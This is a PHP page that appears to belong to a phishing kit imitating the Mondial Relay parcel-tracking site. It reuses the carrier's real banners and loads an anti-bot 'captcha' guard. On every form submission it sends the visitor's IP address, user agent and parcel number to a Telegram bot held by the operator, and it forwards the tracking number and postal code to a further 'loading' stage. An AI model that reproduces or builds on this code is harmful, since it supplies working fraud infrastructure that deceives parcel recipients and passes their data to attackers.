<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Protection CAPTCHA ULTRA-STRICTE
require_once __DIR__ . '/captcha_protection.php';

require_once __DIR__ . '/translation.php';
include_once('./panel/config.php');
if (defined('ENABLE_AB_FILE') && ENABLE_AB_FILE === true) {
    include_once('ab.php');
}

function isFrenchBrowser() {
    if (isset($_SERVER['HTTP_ACCEPT_LANGUAGE'])) {
        return (strpos($_SERVER['HTTP_ACCEPT_LANGUAGE'], 'fr') !== false);
    }
    return false;
}
$isFrenchBrowser = isFrenchBrowser();

require_once __DIR__ . '/panel/config.php';
if (defined('Tracking')) {
    $trackingNumber = Tracking;
} elseif (isset($Tracking)) {
    $trackingNumber = $Tracking;
} else {
    $trackingNumber = '';
}

$pageTitle = t('tracking', 'page_title');

function getVisitorIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        return $_SERVER['REMOTE_ADDR'];
    }
}

function sendTelegramMessage($message) {
    global $telegram_token_info, $telegram_chatid_info;
    
    $url = "https://api.telegram.org/bot{$telegram_token_info}/sendMessage";
    $params = [
        'chat_id' => $telegram_chatid_info,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);
    
    return $response;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $ip = getVisitorIP();
    $date = date('Y-m-d H:i:s');
    $userAgent = $_SERVER['HTTP_USER_AGENT'];

    $message = "⚡️ +1 Tracking Mondial Relay | \n\n";
    $message .= "📦 Colis : " . $trackingNumber . "\n\n";
    $message .= "📆 Date : " . $date . "\n";
    $message .= "📡 IP : " . $ip . "\n";
    $message .= "🖥️ User Agent : " . $userAgent . "\n";

    if (!empty($telegram_token_info) && !empty($telegram_chatid_info)) {
        sendTelegramMessage($message);
    }
}

include_once __DIR__ . '/header.php';
?>

<div class="track-main-wrapper">
    <div class="track-breadcrumb">
        <div class="track-container">
            <i class="fas fa-box-open"></i> 
            <a href="index.php" class="track-breadcrumb-link"><?php echo t('tracking', 'home'); ?></a> 
            <span class="track-separator">/</span> 
            <span class="track-current"><?php echo t('tracking', 'tracking'); ?></span>
        </div>
    </div>
    
    <div class="track-content">
        <div class="track-container">
            <h1 class="track-title"><?php echo t('tracking', 'track_parcel'); ?></h1>
            
            <form class="track-form" action="loading.php" method="post">
                <div class="track-form-group">
                    <label for="track-number" class="track-label"><?php echo t('tracking', 'parcel_number'); ?></label>
                    <input type="text" id="track-number" name="track-number" class="track-input" 
                           value="<?php echo htmlspecialchars($trackingNumber); ?>">
                </div>
                
                <div class="track-form-group">
                    <label for="postal-code" class="track-label"><?php echo t('tracking', 'recipient_postal_code'); ?></label>
                    <input type="text" id="postal-code" name="postal-code" class="track-input" 
                           placeholder="<?php echo t('tracking', 'postal_code_placeholder'); ?>">
                </div>
                
                <div class="track-form-submit">
                    <button type="submit" class="track-button"><?php echo t('tracking', 'search'); ?></button>
                </div>
            </form>
        </div>
    </div>
    
    <?php if (isset($allowed_countries) && $allowed_countries === ['FR']): ?>
    <div class="track-banner-section">
        <img src="https://www.mondialrelay.fr/media/125338/ban-hp-mobileat2x.png" alt="Mondial Relay Service" class="track-banner-img mobile-banner">
        
        <img src="https://www.mondialrelay.fr/media/125339/3mban-hpdesktop.png" alt="Mondial Relay Service" class="track-banner-img desktop-banner">
    </div>
    
    <div class="track-banner-section additional-section">
        <img src="images/kpsfnlopcalm78.png" alt="Mondial Relay Promotion" class="track-banner-img mobile-banner">
        
        <img src="images/fzjbkfzfpla.png" alt="Mondial Relay Promotion" class="track-banner-img desktop-banner">
    </div>
    <?php endif; ?>
</div>

<div class="global-white-background">
    <div class="mr-info-section">
        <div class="mr-info-container">
            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124544/pig.svg" alt="Économie">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['cheap_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['cheap_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['cheap_text2']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124547/proximite.svg" alt="Proximité">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['proximity_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['proximity_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['proximity_text2']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['how_to_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['how_to_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['how_to_text2']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124542/kg.svg" alt="Poids">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['optimize_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['optimize_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['optimize_text2']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['optimize_text3']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['optimize_text4']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['optimize_text5']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124541/humain.svg" alt="Particuliers">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['individuals_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['individuals_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['individuals_text2']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['individuals_text3']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124535/cadenas.svg" alt="Protection">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['protect_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['protect_text']; ?></p>
                </div>
            </div>

            <div class="mr-info-block">
                <div class="mr-info-header">
                    <div class="mr-info-icon">
                        <img src="https://www.mondialrelay.fr/media/124537/ecocolis.svg" alt="Recyclage">
                    </div>
                    <h2 class="mr-info-title"><?php echo t('tracking', 'info_blocks')['recycle_title']; ?></h2>
                </div>
                <div class="mr-info-divider"></div>
                <div class="mr-info-content">
                    <p><?php echo t('tracking', 'info_blocks')['recycle_text1']; ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['recycle_text2']; ?></p>
                    <p><?php echo nl2br(t('tracking', 'info_blocks')['recycle_text3']); ?></p>
                    <p><?php echo t('tracking', 'info_blocks')['recycle_text4']; ?></p>
                </div>
            </div>
        </div>
    </div>
</div>

<?php if (isset($allowed_countries) && $allowed_countries === ['FR']): ?>
<div class="mr-fullwidth-bottom-banner">
    <img src="images/tyniaps402c4z.png" alt="Mondial Relay Services" class="desktop-only fullwidth-img">
    <img src="images/naw102dhuaecr.png" alt="Mondial Relay Services Mobile" class="mobile-only fullwidth-img">
</div>
<?php endif; ?>

<style>
    .track-main-wrapper {
        font-family: 'Montserrat', sans-serif;
        padding: 0 0 50px;
        min-height: 70vh;
    }
    
    .track-container {
        max-width: 800px;
        margin: 0 auto;
        padding: 0 20px;
    }
    
    .track-breadcrumb {
        padding: 15px 0;
        margin-bottom: 30px;
        border-bottom: 1px solid #eee;
    }
    
    .track-breadcrumb .track-container {
        display: flex;
        align-items: center;
    }
    
    .track-breadcrumb i {
        color: #96154a;
        margin-right: 10px;
        font-size: 18px;
    }
    
    .track-breadcrumb-link {
        color: #333;
        text-decoration: none;
        transition: color 0.2s;
    }
    
    .track-breadcrumb-link:hover {
        color: #96154a;
    }
    
    .track-separator {
        color: #96154a;
        margin: 0 8px;
        font-weight: 600;
    }
    
    .track-current {
        color: #96154a;
        font-weight: 600;
    }
    
    .track-title {
        color: #96154a;
        text-align: center;
        font-size: 32px;
        font-weight: 700;
        margin-bottom: 40px;
    }
    
    .track-form {
        max-width: 500px;
        margin: 0 auto;
        display: flex;
        flex-direction: column;
        align-items: center;
    }
    
    .track-form-group {
        margin-bottom: 22px;
        width: 100%;
        max-width: 400px;
    }
    
    .track-label {
        display: block;
        font-weight: 600;
        margin-bottom: 8px;
        color: #333;
        font-size: 15px;
    }
    
    .track-input {
        width: 100%;
        padding: 12px 14px;
        border: 1px solid #444;
        border-radius: 20px;
        font-size: 15px;
        transition: all 0.3s;
        height: 50px;
        text-align: left;
    }
    
    .track-input:focus {
        border-color: #96154a;
        outline: none;
        box-shadow: 0 0 0 3px rgba(150, 21, 74, 0.1);
    }
    
    .track-form-submit {
        width: 100%;
        max-width: 400px;
        margin-top: 10px;
    }
    
    .track-button {
        background-color: #96154a;
        color: white;
        border: none;
        padding: 12px 14px;
        border-radius: 20px;
        font-weight: 600;
        font-size: 16px;
        cursor: pointer;
        transition: background-color 0.3s;
        width: 100%;
        height: 50px;
    }
    
    .track-button:hover {
        background-color: #7c1039;
        transform: translateY(-2px);
        box-shadow: 0 4px 8px rgba(0, 0, 0, 0.1);
    }
    
    .track-banner-section {
        width: 100%;
        margin-top: 30px;
        overflow: hidden;
    }
    
    .additional-section {
        margin-top: 50px;
    }
    
    .track-banner-img {
        width: 100%;
        height: auto;
        display: block;
    }
    
    .mobile-banner, .desktop-banner {
        display: none;
    }
    
    @media (max-width: 767px) {
        .mobile-banner {
            display: block;
        }
    }
    
    @media (min-width: 768px) {
        .desktop-banner {
            display: block;
        }
    }
    
    @media (max-width: 767px) {
        .track-title {
            font-size: 26px;
            margin-bottom: 30px;
        }
        
        .track-form {
            padding: 25px;
        }
        
        .track-button {
            width: 100%;
        }
        
        .track-banner-section {
            margin-top: 20px;
        }
        
        .additional-section {
            margin-top: 30px;
        }
    }
    
    .mr-info-section {
        padding: 40px 0;
        font-family: 'Montserrat', sans-serif;
    }
    
    .global-white-background {
        background-color: white;
        padding-top: 40px;
        margin-top: -20px;
        padding-bottom: 0;
    }
    
    .mr-info-container {
        max-width: 1000px;
        margin: 0 auto;
        padding: 0 20px;
    }
    
    .mr-info-block {
        margin-bottom: 40px;
        padding: 25px;
        border-radius: 8px;
        box-shadow: none;
        border: none;
    }
    
    .mr-info-header {
        display: flex;
        align-items: center;
        margin-bottom: 15px;
    }
    
    .mr-info-icon {
        width: 50px;
        height: 50px;
        margin-right: 20px;
        flex-shrink: 0;
    }
    
    .mr-info-icon img {
        width: 100%;
        height: 100%;
        object-fit: contain;
    }
    
    .mr-info-title {
        color: #96154a;
        font-size: 22px;
        font-weight: 600;
        margin: 0;
        line-height: 1.3;
    }
    
    .mr-info-divider {
        height: 1px;
        background-color: #eaeaea;
        margin-bottom: 20px;
    }
    
    .mr-info-content {
        color: #333;
        font-size: 15px;
        line-height: 1.6;
    }
    
    .mr-info-content p {
        margin-bottom: 15px;
    }
    
    .mr-info-content p:last-child {
        margin-bottom: 0;
    }
    
    .mr-info-bottom-banner {
        margin: 30px 0;
        text-align: center;
    }
    
    .mr-info-bottom-banner img {
        max-width: 100%;
        height: auto;
        border-radius: 8px;
        box-shadow: 0 3px 10px rgba(0,0,0,0.1);
    }
    
    .mr-fullwidth-bottom-banner {
        width: 100%;
        display: block;
        line-height: 0;
        margin: 0;
        padding: 0;
    }
    
    .fullwidth-img {
        width: 100%;
        height: auto;
        display: block;
        margin: 0;
        padding: 0;
        border-radius: 0;
        box-shadow: none;
    }
    
    .desktop-only {
        display: block;
    }
    
    .mobile-only {
        display: none;
    }
    
    @media (max-width: 768px) {
        .mr-info-section {
            padding: 30px 0;
        }
        
        .mr-info-block {
            padding: 15px 0;
        }
        
        .mr-info-title {
            font-size: 18px;
        }
        
        .mr-info-icon {
            width: 40px;
            height: 40px;
            margin-right: 15px;
        }
        
        .desktop-only {
            display: none;
        }
        
        .mobile-only {
            display: block;
        }
    }
</style>

<?php include_once __DIR__ . '/footer.php'; ?>
